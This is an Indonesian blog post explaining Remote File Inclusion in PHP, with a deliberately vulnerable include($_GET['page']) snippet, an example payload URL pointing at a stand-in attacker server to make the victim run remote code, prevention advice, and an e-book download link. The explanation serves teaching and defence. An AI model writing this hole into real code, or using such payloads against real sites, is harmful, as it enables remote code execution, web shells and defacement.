---
title: Download E-Book Penjelasan tentang Bug Remote File Inclusion (RFI)
date: '2018-12-14T07:20:00+07:00'
lastmod: '2026-12-14T03:00:00+07:00'
url: /download-e-book-penjelasan-tentang-bug-remote-file-inclusion-lfi/
author: Danang Avan Maulana
categories:
- Deface
- E-Book
- Exploit
- Remote File inclusion
- RFI
tags: []
description: Penjelasan singkat bug Remote File Inclusion (RFI) di aplikasi PHP, cara kerjanya, dampaknya, dan cara mencegahnya, beserta tautan e-book.
wp_id: 2689
authors:
- dalpan
---

## Apa itu Remote File Inclusion (RFI)?

**Remote File Inclusion (RFI)** adalah kerentanan pada aplikasi web yang membuat aplikasi memuat dan menjalankan file dari server lain. Kerentanan ini muncul ketika aplikasi memakai input pengguna untuk menentukan file yang di-*include*, tanpa validasi yang benar.

Contoh kode PHP yang rentan:

```php
<?php
// index.php?page=kontak.php
include($_GET['page']);
?>
```

Kalau parameter `page` diisi alamat file milik penyerang, misalnya `?page=http://server-penyerang/kode.txt`, server korban akan mengunduh file itu dan **menjalankannya sebagai kode PHP**. Akibatnya penyerang bisa menjalankan perintah apa pun di server korban (*remote code execution*): menanam web shell, mencuri data, mengubah tampilan situs (*deface*), atau menjadikan server sebagai batu loncatan untuk serangan lain.

Di PHP, RFI hanya bisa terjadi jika pengaturan `allow_url_include` aktif. Sejak PHP 5.2 pengaturan ini mati secara bawaan, sehingga RFI sekarang jauh lebih jarang ditemukan. Namun pola kode yang sama tetap rentan terhadap **Local File Inclusion (LFI)**, yaitu memuat file yang sudah ada di server, seperti file konfigurasi atau log.

## Cara mencegahnya

- Jangan pernah memakai input pengguna langsung di `include`, `require`, atau fungsi sejenis.
- Gunakan **daftar file yang diizinkan** (*allowlist*), misalnya memetakan nilai `page=kontak` ke file `kontak.php` di dalam kode.
- Pastikan `allow_url_include` tetap `Off` di konfigurasi PHP.

## Unduh e-book

E-book berisi penjelasan lebih lengkap tentang RFI bisa diunduh di sini:

[Download e-book](https://drive.google.com/file/d/1fzY6PjoACXp5i60PCEXLus-IyHUGg0mj/view?usp=sharing)
